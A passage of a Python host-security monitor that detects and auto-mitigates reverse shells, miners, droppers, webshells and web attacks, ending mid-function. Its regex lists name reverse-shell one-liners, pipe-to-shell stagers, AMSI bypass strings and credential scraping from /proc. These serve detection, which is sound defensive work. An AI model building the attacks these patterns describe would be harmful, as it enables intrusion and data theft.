#!/usr/bin/env python3
"""
Active SOC Security Watcher & Auto-Mitigator for mances-pc.

Lightweight (< 25 MB RAM, Python 3 stdlib only, 100% standalone via cron — zero AI):

7 Detection & Active Defense Modules:
1. Runtime Process & RCE Auto-Kill      : Reverse shell, crypto-miner, /tmp|/dev/shm|memfd binaries,
                                          and web-server (nginx/php) shell spawning.
2. Backdoor / Webshell Auto-Quarantine  : Double extensions (.php.xlsx, .xlsx.php), dangerous exts
                                          (.exe/.bat/.asp/.aspx/.jsp/.ps1/.dll), polyglot magic-byte
                                          mismatch (<?php/MZ/ELF inside .xlsx/.jpg/.pdf), webshell &
                                          Node2Shell signatures (reversible chmod 000 quarantine).
3. Network C2 & Rogue Listening Port    : Outbound C2/reverse-shell sockets from shells/interpreters,
                                          known backdoor ports (4444, 1337, 9001, etc.), and sudden
                                          new unknown listening TCP ports.
4. Web Attack Detector (SQLi/RCE/Probe) : Inspects Nginx/web logs for SQLi, React2Shell/Node2Shell/
                                          PHP RCE, Log4Shell, path traversal, and .env/.git probing.
5. Rogue Docker Container Watcher       : Detects newly spawned unknown containers or privileged/
                                          host-root mounts unexpectedly appearing.
6. Privilege Escalation & Sudo Abuse    : Detects failed sudo, user-not-in-sudoers, su to root,
                                          and useradd/usermod changes in /var/log/auth.log.
7. Persistence Integrity Monitor (FIM)  : SHA-256 baseline on ~/.ssh/authorized_keys, crontab,
                                          ~/.bashrc, ~/.profile, /etc/passwd, /etc/group,
                                          /etc/cron.d, and user systemd units.
"""

from __future__ import annotations

import argparse
import hashlib
import html
import json
import os
import re
import shutil
import signal
import sys
import time
import urllib.parse
from collections import Counter, defaultdict
from datetime import datetime
from pathlib import Path
from typing import Any

BASE_DIR = Path(__file__).resolve().parent
DEFAULT_ENV_PATH = BASE_DIR / ".env"
STATE_PATH = BASE_DIR / "security-state.json"
QUARANTINE_DIR = BASE_DIR / "quarantine"
DIVIDER = "━━━━━━━━━━━━━━━━━━━━━━"

sys.path.insert(0, str(BASE_DIR))
import monitor  # noqa: E402

# ==============================================================================
# Detection Signatures & Rules
# ==============================================================================

MINER_PATTERNS = [
    re.compile(r"\b(xmrig|kdevtmpfsi|kinsing|minerd|cpuminer|ethminer|t-rex|nbminer)\b", re.IGNORECASE),
    re.compile(r"stratum\+(tcp|ssl)://", re.IGNORECASE),
    re.compile(r"(moneroocean|hashvault|supportxmr|nanopool)", re.IGNORECASE),
]

REVSHELL_PATTERNS = [
    re.compile(r"/dev/(tcp|udp)/\d{1,3}(?:\.\d{1,3}){3}/\d+"),
    re.compile(r"\b(?:ba)?sh\s+-i\s+>&\s*/dev/"),
    re.compile(r"\bnc(?:at)?\b.*\s+-e\s+/(?:bin|usr/bin)/(?:ba)?sh"),
    re.compile(r"mkfifo\s+/tmp/\S+.*(?:nc|ncat|telnet)\b"),
    re.compile(r"python[23]?\s+-c\s+.*(?:pty\.spawn|socket\.socket).*connect", re.IGNORECASE),
    re.compile(r"socat\b.*exec:(?:/bin/)?(?:ba)?sh", re.IGNORECASE),
    re.compile(r"perl\s+-e\s+.*socket.*exec", re.IGNORECASE),
]

DROPPER_PATTERNS = [
    # Linux curl/wget pipe-to-shell or download-and-exec stagers
    re.compile(r"\b(?:curl|wget)\b[^\n]{0,220}\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b", re.IGNORECASE),
    re.compile(r"\b(?:curl|wget)\b[^\n]{0,220}(?:-o|-O)\s*/(?:tmp|dev/shm|var/tmp)/\S+[^\n]{0,120}(?:chmod\s+\+x|&&|\|\||;)", re.IGNORECASE),
    re.compile(r"\bbase64\s+(?:-d|--decode)\b[^\n]{0,120}\|\s*(?:ba|da|z)?sh\b", re.IGNORECASE),
    re.compile(r"\bpython[23]?\s+-c\s+[^\n]{0,260}(?:urllib|requests|http\.client)[^\n]{0,160}(?:exec|eval|system|popen)", re.IGNORECASE),
    re.compile(r"\bphp\s+-r\s+[^\n]{0,260}(?:file_get_contents|curl_exec)[^\n]{0,160}(?:eval|system|exec)", re.IGNORECASE),
    # PowerShell / Windows-style obfuscated download-and-execute & AMSI bypass stagers
    re.compile(r"\b(?:powershell|pwsh)\b[^\n]{0,300}(?:WebClient|DownloadFile|DownloadString|DownloadData|AmsiUtils|amsiInitFailed|Invoke-Expression|\bIEX\b|-EncodedCommand|-enc\b)", re.IGNORECASE),
    re.compile(r"(?:System\.Net\.WebClient|AmsiUtils|amsiInitFailed)", re.IGNORECASE),
    re.compile(r"(?:DownloadFile|DownloadString|DownloadData)\s*[\(\"'@]?", re.IGNORECASE),
    # Process memory dump & /proc secret scraping (post-RCE credential harvesting)
    re.compile(r"\b(?:gcore|gdb\b[^\n]{0,80}(?:-p|--pid)|procdump)\b", re.IGNORECASE),
    re.compile(r"/proc/(?:\d+|\*)/mem\b", re.IGNORECASE),
    re.compile(r"\b(?:cat|strings|grep|tr|dd)\b[^\n]{0,120}/proc/(?:\d+|\*)/environ\b", re.IGNORECASE),
]

DNS_EXFIL_PATTERNS = [
    # nslookup <exfil-subdomain> <attacker-ip>  OR  dig @<attacker-ip> <exfil-subdomain>
    re.compile(r"(?:^|[;&|\s])nslookup\s+[^\n]{1,180}\s+(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
    re.compile(r"(?:^|[;&|\s])dig\s+[^\n]{0,120}@(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
    # `host <domain> <attacker-ip>` only as an actual command (never CLI flags like `--host 0.0.0.0`)
    re.compile(r"(?:^|[;&|]\s*)host\s+[a-zA-Z0-9._-]+\.[a-zA-Z]{2,}\s+(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
]

SAFE_DNS_RESOLVERS = {
    "0.0.0.0",
    "127.0.0.1",
    "127.0.0.53",
    "127.0.0.54",
    "1.1.1.1",
    "1.0.0.1",
    "8.8.8.8",
    "8.8.4.4",
    "9.9.9.9",
    "149.112.112.112",
    "100.100.100.100",
}


def deobfuscate_command(text: str) -> str:
    """
    Normalize common attacker obfuscation before pattern matching:
    - URL decoding (%20, %27, etc.)
    - String concatenation ('ht' + 'tp://', 'Down' + 'load' + 'File', 'Amsi' + 'Utils')
    - Empty quote splitting (c''url, w""get) and $IFS whitespace tricks
    """
    s = urllib.parse.unquote(text)
    # Collapse PowerShell/JS/PHP string concat: 'a' + 'b', "a"+"b", 'a'.'b'
    prev = None
    while prev != s:
        prev = s
        s = re.sub(r"'\s*\+\s*'", "", s)
        s = re.sub(r'"\s*\+\s*"', "", s)
        s = re.sub(r"'\s*\.\s*'", "", s)
        s = re.sub(r'""|\'\'', "", s)
    s = s.replace("${IFS}", " ").replace("$IFS", " ")
    # Collapse PowerShell backtick obfuscation like Down`load`File
    s = re.sub(r"(?<=[A-Za-z])`(?=[A-Za-z])", "", s)
    return s


WEB_PARENT_COMMS = {
    "nginx",
    "php-fpm",
    "php-fpm7.4",
    "php-fpm8.2",
    "php-fpm8.3",
    "php-fpm8.4",
    "php",
    "apache2",
    "httpd",
    "caddy",
}
SUSPICIOUS_WEB_CHILDREN = {
    "sh",
    "bash",
    "dash",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "curl",
    "wget",
    "perl",
    "python",
    "python3",
}

SHELL_OUTBOUND_COMMS = {"sh", "bash", "dash", "nc", "ncat", "netcat", "socat", "php", "php-fpm"}
KNOWN_C2_PORTS = {4444, 4445, 1337, 31337, 5555, 6666, 6667, 6697, 12345, 54321}

SAFE_TMP_EXE_KEYWORDS = (
    "remotion",
    "chromium",
    "chrome",
    "electron",
    "blender",
    "puppeteer",
    "9remote",
    "appimage",
    ".mount_",
    "antigravity",
    "agy",
    "vscode",
    "pyinstaller",
    "_mei",
)

DANGEROUS_EXTENSIONS = {
    ".exe",
    ".bat",
    ".cmd",
    ".com",
    ".scr",
    ".vbs",
    ".vbe",
    ".ps1",
    ".psm1",
    ".dll",
    ".asp",
    ".aspx",
    ".ashx",
    ".asmx",
    ".jsp",
    ".jspx",
    ".phtml",
    ".phar",
    ".php3",
    ".php4",
    ".php5",
    ".php7",
}

DOUBLE_EXT_RE = re.compile(
    r"(?:\.(?:php\d?|phtml|phar|aspx?|jspx?|exe|bat|cmd|ps1)\.[a-z0-9]{1,8}$|"
    r"\.(?:xlsx?|docx?|pdf|jpe?g|png|gif|webp|csv|txt)\.(?:php\d?|phtml|phar|aspx?|jsp|sh|exe|bat)$)",
    re.IGNORECASE,
)

POLYGLOT_CHECK_EXTS = {
    ".xlsx",
    ".xls",
    ".docx",
    ".doc",
    ".pdf",
    ".jpg",
    ".jpeg",
    ".png",
    ".gif",
    ".webp",
    ".csv",
    ".txt",
}

WEBSHELL_CONTENT_PATTERNS: list[tuple[str, re.Pattern[bytes]]] = [
    (
        "PHP obfuscated eval/decode webshell",
        re.compile(
            rb"eval\s*\(\s*(?:@?\s*)?(?:base64_decode|gzinflate|gzuncompress|str_rot13|\$_(?:GET|POST|REQUEST|COOKIE))",
            re.IGNORECASE,
        ),
    ),
    (
        "PHP command execution from HTTP input",
        re.compile(
            rb"(?:system|shell_exec|passthru|exec|proc_open|popen)\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)",
            re.IGNORECASE,
        ),
    ),
    (
        "PHP assert() webshell",
        re.compile(rb"assert\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)", re.IGNORECASE),
    ),
    (
        "PHP file_put_contents dropper from HTTP input",
        re.compile(rb"file_put_contents\s*\([^;\n]{0,120}\$_(?:GET|POST|REQUEST)", re.IGNORECASE),
    ),
    (
        "Node.js RCE / child_process from HTTP req",
        re.compile(rb"child_process[^\n]{0,80}exec(?:Sync)?\s*\([^\n]{0,80}req\.(?:query|body|params)", re.IGNORECASE),
    ),
    (
        "Crypto-miner stratum config",
        re.compile(rb"stratum\+(?:tcp|ssl)://|xmrig", re.IGNORECASE),
    ),
]

WEB_ATTACK_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "SQL Injection",
        re.compile(
            r"(?:union(?:\+|%20|\s)+select|information_schema|sleep\(\d+\)|benchmark\(|waitfor(?:\+|%20)delay|(?:'|%27)(?:\+|%20)?or(?:\+|%20)?(?:'|%27)?1(?:'|%27)?=(?:'|%27)?1)",
            re.IGNORECASE,
        ),
    ),
    (
        "RCE / React2Shell / Node2Shell / Stager",
        re.compile(
            r"(?:\$\{jndi:|__proto__|constructor\.prototype|child_process|shell_exec|base64_decode|/bin/(?:ba)?sh|cmd\.exe|powershell|pwsh|AmsiUtils|WebClient|DownloadFile|DownloadString|DownloadData|Add-Type|certutil|wget(?:\+|%20|\s)+http|curl(?:\+|%20|\s)+http|nslookup(?:\+|%20|\s)+|/actuator/heapdump|/debug/pprof/heap|next-action.*constructor)",
            re.IGNORECASE,
        ),
    ),
    (
        "Path Traversal / LFI",
        re.compile(r"(?:\.\./|\.\.%2f|%2e%2e%2f|/etc/passwd|/etc/shadow|/proc/self/environ)", re.IGNORECASE),
    ),
    (
        "Secret / Admin Probing",
        re.compile(r"(?:/\.env\b|/\.git/config|/wp-login\.php|/xmlrpc\.php|/phpmyadmin|/vendor/phpunit)", re.IGNORECASE),
    ),
]

PRIVESC_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("USER NOT IN SUDOERS", re.compile(r"sudo:\s+(?P<user>\S+)\s+:\s+user NOT in sudoers.*COMMAND=(?P<cmd>.*)")),
    ("SUDO AUTH GAGAL", re.compile(r"sudo:\s+(?P<user>\S+)\s+:\s+(?:\d+\s+)?incorrect password attempts?.*COMMAND=(?P<cmd>.*)")),
    ("USER BARU DIBUAT", re.compile(r"useradd\[\d+\]:\s+new user:\s+name=(?P<user>[^,\s]+)")),
    ("AKSES GRUP SUDO DIUBAH", re.compile(r"usermod\[\d+\]:\s+add '(?P<user>[^']+)' to group '(?:sudo|wheel|docker|root)'")),
    ("SU KE ROOT GAGAL", re.compile(r"su\[\d+\]:\s+FAILED SU \(to root\)\s+(?P<user>\S+)")),
]

SKIP_DIR_NAMES = {
    "node_modules",
    ".git",
    "vendor",
    "quarantine",
    "__pycache__",
    ".ICE-unix",
    ".X11-unix",
    ".XIM-unix",
    ".font-unix",
    "snap.discord",
    "node-compile-cache",
    ".cache",
}
SKIP_DIR_PREFIXES = (
    "remotion-",
    "puppeteer_",
    "react-motion-",
    "blender_",
    "hsperfdata_",
    "snap-private-tmp",
    "systemd-private-",
    "mances-tg-backup-",
    "android-",
)

TEXT_SCAN_EXTS = {
    ".php",
    ".phtml",
    ".phar",
    ".inc",
    ".js",
    ".cjs",
    ".mjs",
    ".sh",
    ".py",
    ".pl",
    ".cgi",
    ".asp",
    ".aspx",
    ".jsp",
}

NGINX_LOG_RE = re.compile(
    r'^(?P<ip>[0-9a-fA-F:.]+)\s+\S+\s+\S+\s+\[[^\]]+\]\s+"(?P<method>[A-Z]+)\s+(?P<uri>\S+)\s+HTTP/[^"]+"\s+(?P<status>\d{3})'
)


def get_sec_config() -> dict[str, Any]:
    base_cfg = monitor.get_config()
    watch_dirs_raw = os.environ.get(
        "SECURITY_WATCH_DIRS",
        "/var/www,/tmp,/dev/shm,/var/tmp",
    )
    watch_dirs = [Path(p.strip()) for p in watch_dirs_raw.split(",") if p.strip()]
    web_containers_raw = os.environ.get("SECURITY_WEB_CONTAINERS", "nginx")
    web_containers = [c.strip() for c in web_containers_raw.split(",") if c.strip()]
    base_cfg.update(
        {
            "auto_mitigate": os.environ.get("SECURITY_AUTO_MITIGATE", "true").strip().lower()
            in ("1", "true", "yes", "on"),
            "watch_dirs": watch_dirs,
            "web_containers": web_containers,
            "sec_state_path": Path(os.environ.get("SECURITY_STATE_FILE", str(STATE_PATH))),
            "quarantine_dir": Path(os.environ.get("SECURITY_QUARANTINE_DIR", str(QUARANTINE_DIR))),
            "max_file_scan_bytes": int(os.environ.get("SECURITY_MAX_FILE_BYTES", str(5 * 1024 * 1024))),
        }
    )
    return base_cfg


def load_sec_state(path: Path) -> dict[str, Any]:
    default: dict[str, Any] = {
        "initialized": False,
        "known_files": {},
        "fim_hashes": {},
        "known_containers": {},
        "known_listen_ports": [],
        "auth_privesc_inode": None,
        "auth_privesc_offset": 0,
        "alerted_pids": {},
        "alerted_files": {},
        "alerted_net": {},
        "alerted_web": {},
    }
    if not path.is_file():
        return default
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        for k, v in default.items():
            data.setdefault(k, v)
        return data
    except Exception:
        return default


def save_sec_state(path: Path, state: dict[str, Any]) -> None:
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(state, indent=2), encoding="utf-8")
    os.chmod(tmp, 0o600)
    tmp.replace(path)


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def sha256_path(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def fmt_size(size_b: int) -> str:
    if size_b >= 1024**2:
        return f"{size_b / (1024**2):.1f} MB"
    if size_b >= 1024:
        return f"{size_b / 1024:.1f} KB"
    return f"{size_b} B"


def soc_header(icon: str, badge: str, title: str, hostname: str, simulated: bool = False) -> list[str]:
    sim_tag = "[SIMULASI] " if simulated else ""
    return [
        f"{icon} <b>{sim_tag}{html.escape(title)}</b>",
        f"<code>[{html.escape(badge)}]</code>  🖥️ <code>{html.escape(hostname)}</code>",
        f"⏰ {html.escape(monitor.now_short_str())}",
        DIVIDER,
    ]


# ==============================================================================
# 1. Runtime Process & RCE / Reverse Shell / Miner Auto-Kill
# ==============================================================================


def list_processes() -> list[dict[str, Any]]:
    out = monitor._run_cmd(["ps", "-eo", "pid,ppid,user,comm,args"], timeout=6)
    procs: list[dict[str, Any]] = []
    my_pid = str(os.getpid())
    for line in out.splitlines()[1:]:
        parts = line.strip().split(None, 4)
        if len(parts) < 4:
            continue
        pid, ppid, user, comm = parts[:4]
        args = parts[4] if len(parts) > 4 else comm
        if pid == my_pid or "security_watcher.py" in args or "test_security_watcher.py" in args:
            continue
        exe_path = ""
        try:
            exe_path = os.readlink(f"/proc/{pid}/exe")
        except OSError:
            pass
        procs.append(
            {
                "pid": pid,
                "ppid": ppid,
                "user": user,
                "comm": comm,
                "args": args,
                "exe": exe_path,
            }
        )
    return procs


def classify_process(proc: dict[str, Any], by_pid: dict[str, dict[str, Any]]) -> dict[str, Any] | None:
    raw_args = proc["args"]
    args = deobfuscate_command(raw_args)
    exe = proc.get("exe", "")
    comm = proc["comm"]

    for pat in MINER_PATTERNS:
        if pat.search(args) or pat.search(exe):
            return {
                "category": "CRYPTO-MINER",
                "severity": "CRITICAL",
                "reason": "Proses cocok dengan signature crypto-miner ilegal",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in REVSHELL_PATTERNS:
        if pat.search(args):
            return {
                "category": "REVERSE SHELL / RCE",
                "severity": "CRITICAL",
                "reason": "Command line teridentifikasi sebagai reverse shell aktif",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in DROPPER_PATTERNS:
        if pat.search(args):
            return {
                "category": "DOWNLOAD-EXEC STAGER / DROPPER",
                "severity": "CRITICAL",
                "reason": "Terdeteksi payload download-and-execute / stager (termasuk teknik obfuscation)",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    for pat in DNS_EXFIL_PATTERNS:
        m = pat.search(args)
        if m:
            dns_ip = m.group("dns_ip")
            if dns_ip not in SAFE_DNS_RESOLVERS and not monitor.is_trusted_ssh_ip(
                dns_ip, ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10"]
            ):
                return {
                    "category": "DNS EXFILTRATION / C2 CALLBACK",
                    "severity": "CRITICAL",
                    "reason": f"Query DNS diarahkan langsung ke server IP asing ({dns_ip}) — indikasi DNS tunneling/callback RCE",
                    "auto_kill": True,
                    "proc": proc,
                    "parent": by_pid.get(proc["ppid"]),
                }

    exe_low = exe.lower()
    if exe_low.startswith(("/tmp/", "/dev/shm/", "/var/tmp/", "memfd:")):
        if not any(kw in exe_low or kw in args.lower() for kw in SAFE_TMP_EXE_KEYWORDS):
            return {
                "category": "BINARY ILEGAL (/TMP · MEMFD)",
                "severity": "CRITICAL",
                "reason": f"Binary dieksekusi langsung dari lokasi terlarang ({exe})",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc["ppid"]),
            }

    parent = by_pid.get(proc["ppid"])
    if parent and parent["comm"] in WEB_PARENT_COMMS and comm in SUSPICIOUS_WEB_CHILDREN:
        return {
            "category": "WEB RCE (SHELL SPAWN)",
            "severity": "CRITICAL",
            "reason": f"Layanan web ({parent['comm']} PID {parent['pid']}) menjalankan shell/downloader ({comm})",
            "auto_kill": False,
            "proc": proc,
            "parent": parent,
        }

    return None


def find_container_for_pid(pid_str: str) -> str | None:
    """Resolve a host PID to its Docker container name via /proc/<pid>/cgroup (if containerized)."""
    try:
        cgroup = Path(f"/proc/{pid_str}/cgroup").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    m = re.search(r"(?:docker[-/]|containers/|cri-containerd-)([0-9a-f]{12,64})", cgroup)
    if not m:
        return None
    cid_prefix = m.group(1)[:12]
    out = monitor._run_cmd(["docker", "ps", "--no-trunc", "--format", "{{.ID}}\t{{.Names}}"], timeout=6)
    for line in out.splitlines():
        parts = line.strip().split("\t", 1)
        if len(parts) == 2 and parts[0].startswith(cid_prefix):
            return parts[1]
    return None


def pause_docker_container(container_name: str) -> tuple[bool, str]:
    """Freeze a compromised container instantly via cgroup freezer (reversible with docker unpause)."""
    proc = monitor._run_cmd(["docker", "pause", container_name], timeout=8)
    if container_name in proc:
        return True, f"CONTAINER PAUSED ({container_name}) ✅"
    return False, f"Gagal pause {container_name}"


def try_kill_process(pid_str: str) -> tuple[bool, str, str | None]:
    """Kill rogue process; if permission denied inside a Docker container, auto-pause the container."""
    container_name = find_container_for_pid(pid_str)
    try:
        os.kill(int(pid_str), signal.SIGKILL)
        if container_name:
            ok_p, p_msg = pause_docker_container(container_name)
            if ok_p:
                return True, f"AUTO-KILLED + {p_msg}", container_name
        return True, "AUTO-KILLED (SIGKILL) ✅", container_name
    except ProcessLookupError:
        return True, "Proses sudah berhenti", container_name
    except PermissionError:
        if container_name:
            ok_p, p_msg = pause_docker_container(container_name)
            return ok_p, p_msg, container_name
        return False, "Butuh root (manual kill)", None
    except Exception as exc:
        return False, f"Gagal kill ({type(exc).__name__})", container_name


def format_process_alert(
    hostname: str,
    finding: dict[str, Any],
    action_status: str,
    container_name: str | None = None,
    simulated: bool = False,
) -> str:
    p = finding["proc"]
    parent = finding.get("parent")
    parent_lbl = f"{parent['comm']} ({parent['pid']})" if parent else f"PID {p['ppid']}"
    mitigated = ("AUTO-KILLED" in action_status) or ("CONTAINER PAUSED" in action_status)
    icon = "🛡️" if mitigated else "🆘"
    badge = f"{finding.get('severity', 'CRITICAL')} · AUTO-MITIGATED" if mitigated else "CRITICAL · ACTION NEEDED"
    title = f"PROSES BERBAHAYA: {finding['category']}"

    box = [
        f"PID / User : {p['pid']} ({p['user']})",
        f"Induk      : {monitor.trunc(parent_lbl, 22)}",
        f"Proses     : {monitor.trunc(p['comm'], 22)}",
        f"Binary     : {monitor.trunc(p.get('exe') or '-', 22)}",
        f"Mitigasi   : {monitor.trunc(action_status, 22)}",
    ]
    if container_name:
        box.append(f"Container  : {monitor.trunc(container_name, 22)}")
    lines = soc_header(icon, badge, title, hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"🔍 <b>Analisa:</b> {html.escape(finding['reason'])}",
            f"💻 <b>Command:</b>\n<code>{html.escape(monitor.trunc(p['args'], 220))}</code>",
        ]
    )
    if mitigated:
        lines.extend(
            [
                "",
                "✅ <b>Status:</b> Ancaman telah dihentikan/dibekukan otomatis tanpa menunggu intervensi manual.",
            ]
        )
        if container_name and "PAUSED" in action_status:
            lines.extend(
                [
                    "⚡ <b>Audit / Unpause Container</b>",
                    f"<pre>docker logs --tail 50 {html.escape(container_name)}\ndocker unpause {html.escape(container_name)}</pre>",
                ]
            )
        else:
            lines.extend(
                [
                    "⚡ <b>Audit Lanjutan</b>",
                    "<pre>ss -tunap | grep ESTABLISHED\nlast -n 5</pre>",
                ]
            )
    else:
        lines.extend(
            [
                "",
                "⚡ <b>Tindakan Cepat</b>",
                f"<pre>sudo kill -9 {html.escape(p['pid'])}\nps -ef | grep {html.escape(p['ppid'])}</pre>",
            ]
        )
    return "\n".join(lines)


def check_processes(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    procs = list_processes()
    by_pid = {p["pid"]: p for p in procs}
    now_ts = time.time()
    alerted: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_pids", {}).items() if now_ts - ts < 3600
    }

    for proc in procs:
        finding = classify_process(proc, by_pid)
        if not finding:
            continue
        key = f"{proc['pid']}:{proc['comm']}:{finding['category']}"
        if key in alerted:
            continue

        action_status = "Alert Only"
        container_name: str | None = None
        if finding["auto_kill"] and cfg["auto_mitigate"] and not dry_run:
            _, action_status, container_name = try_kill_process(proc["pid"])
            exe = proc.get("exe", "")
            if exe.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")) and Path(exe).is_file():
                try:
                    os.chmod(exe, 0o000)
                except OSError:
                    pass
        elif finding["auto_kill"] and cfg["auto_mitigate"] and dry_run:
            action_status = "Akan AUTO-KILL / PAUSE (dry-run)"

        msg = format_process_alert(cfg["hostname"], finding, action_status, container_name=container_name)
        monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
        alerts.append(msg)
        alerted[key] = now_ts

    if not dry_run:
        state["alerted_pids"] = alerted
    return alerts


# ==============================================================================
# 2. File / Webshell / Backdoor Auto-Quarantine
# ==============================================================================


def inspect_file_for_threat(path: Path, max_bytes: int = 5 * 1024 * 1024) -> tuple[str, str] | None:
    name = path.name
    lower_name = name.lower()
    suffix = path.suffix.lower()

    if DOUBLE_EXT_RE.search(lower_name):
        return "DOUBLE-EXTENSION BACKDOOR", f"Nama file memakai trik ekstensi ganda ({name})"

    if suffix in DANGEROUS_EXTENSIONS:
        return "EKSTENSI BERBAHAYA", f"Ekstensi terlarang ({suffix}) muncul di folder pantauan"

    try:
        st = path.stat()
    except OSError:
        return None
    if st.st_size == 0 or st.st_size > max_bytes:
        return None

    try:
        with open(path, "rb") as fh:
            head = fh.read(4096)
    except OSError:
        return None

    p_str = str(path)
    if head.startswith(b"\x7fELF") and p_str.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")):
        if not any(kw in p_str.lower() for kw in SAFE_TMP_EXE_KEYWORDS):
            return "BINARY ELF DI /TMP", "Binary executable Linux (ELF) baru terdeteksi di folder temp"

    if suffix in POLYGLOT_CHECK_EXTS:
        if head.startswith(b"MZ\x90\x00"):
            return "FILE PALSU (EXE TERSEMBUNYI)", f"Header Windows EXE (MZ) disamarkan sebagai {suffix}"
        if head.startswith(b"\x7fELF"):
            return "FILE PALSU (ELF TERSEMBUNYI)", f"Header Linux ELF disamarkan sebagai {suffix}"
        if re.search(rb"<\?php|<\?=\s*\$", head, re.IGNORECASE):
            return "FILE PALSU (PHP DI DOKUMEN)", f"Payload PHP terdeteksi di dalam file {suffix}"

    if suffix in TEXT_SCAN_EXTS or head.startswith(b"<?php") or head.startswith(b"#!"):
        try:
            content = path.read_bytes()[: min(st.st_size, 512 * 1024)]
        except OSError:
            return None
        for label, pat in WEBSHELL_CONTENT_PATTERNS:
            if pat.search(content):
                return "SIGNATURE WEBSHELL / RCE", label

    return None


def quarantine_file(path: Path, quarantine_dir: Path, reason: str) -> tuple[bool, str, str, str]:
    """Safely quarantine a file: chmod 000 + move to quarantine_dir + manifest.jsonl."""
    file_sha = "-"
    try:
        file_sha = sha256_path(path)
        quarantine_dir.mkdir(parents=True, exist_ok=True)
        os.chmod(quarantine_dir, 0o700)
        ts = datetime.now().astimezone().strftime("%Y%m%d_%H%M%S")
        safe_name = re.sub(r"[^a-zA-Z0-9._-]", "_", path.name)
        dest = quarantine_dir / f"{ts}_{safe_name}.quarantined"
        shutil.move(str(path), str(dest))
        os.chmod(dest, 0o000)

        manifest = quarantine_dir / "manifest.jsonl"
        entry = {
            "ts": monitor.now_short_str(),
            "original_path": str(path),
            "quarantine_path": str(dest),
            "sha256": file_sha,
            "reason": reason,
        }
        with open(manifest, "a", encoding="utf-8") as mf:
            mf.write(json.dumps(entry) + "\n")
        os.chmod(manifest, 0o600)
        return True, "AUTO-KARANTINA ✅", str(dest), file_sha
    except PermissionError:
        return False, "Butuh root (chmod manual)", str(path), file_sha
    except Exception as exc:
        return False, f"Gagal ({type(exc).__name__})", str(path), file_sha


def format_file_threat_alert(
    hostname: str,
    file_path: str,
    file_size_str: str,
    file_sha256: str,
    threat_type: str,
    detail: str,
    action_status: str,
    quarantined_path: str | None = None,
    simulated: bool = False,
) -> str:
    is_q = "AUTO-KARANTINA" in action_status
    icon = "🛡️" if is_q else "🚨"
    badge = "HIGH · AUTO-QUARANTINED" if is_q else "CRITICAL · MANUAL ACTION"
    title = f"FILE BACKDOOR: {threat_type}"

    box = [
        f"Nama File : {monitor.trunc(Path(file_path).name, 23)}",
        f"Ukuran    : {file_size_str}",
        f"SHA-256   : {file_sha256[:16]}…",
        f"Mitigasi  : {monitor.trunc(action_status, 23)}",
    ]
    lines = soc_header(icon, badge, title, hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"📂 <b>Lokasi Asal:</b> <code>{html.escape(file_path)}</code>",
            f"🔍 <b>Indikasi:</b> {html.escape(detail)}",
        ]
    )
    if is_q and quarantined_path:
        lines.extend(
            [
                f"🔒 <b>Karantina:</b> <code>{html.escape(quarantined_path)}</code>",
                "ℹ️ File sudah dilumpuhkan (<code>chmod 000</code>), tidak dihapus permanen agar aman diaudit/dipulihkan.",
            ]
        )
    else:
        lines.extend(
            [
                "",
                "⚡ <b>Karantina Cepat</b>",
                f"<pre>sudo chmod 000 {html.escape(file_path)}\nhead -n 20 {html.escape(file_path)}</pre>",
            ]
        )
    return "\n".join(lines)


def _iter_watch_files(watch_dirs: list[Path]) -> list[Path]:
    found: list[Path] = []
    # Also scan top-level $HOME and ~/.local/bin (depth 1) for dropped attacker payloads
    home_top = Path.home()
    for shallow_dir in [home_top, home_top / ".local" / "bin"]:
        if shallow_dir.is_dir():
            try:
                for item in shallow_dir.iterdir():
                    if item.is_file() and not item.is_symlink():
                        found.append(item)
            except OSError:
                pass

    for watch_root in watch_dirs:
        if not watch_root.is_dir():
            continue
        for root, dirs, files in os.walk(watch_root):
            dirs[:] = [
                d for d in dirs if d not in SKIP_DIR_NAMES and not d.startswith(SKIP_DIR_PREFIXES)
            ]
            for fname in files:
                fpath = Path(root) / fname
                if not fpath.is_symlink():
                    found.append(fpath)
    return found


def check_files(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    known: dict[str, int] = dict(state.get("known_files", {}))
    alerted_files: dict[str, float] = dict(state.get("alerted_files", {}))
    initialized = bool(state.get("initialized", False))
    now_ts = time.time()
    seen_now: set[str] = set()

    for fpath in _iter_watch_files(cfg["watch_dirs"]):
        p_str = str(fpath)
        try:
            st = fpath.lstat()
        except OSError:
            continue
        if not os.path.isfile(fpath) or os.path.islink(fpath):
            continue
        seen_now.add(p_str)
        mtime_ns = st.st_mtime_ns

        if initialized and known.get(p_str) == mtime_ns:
            continue
        known[p_str] = mtime_ns

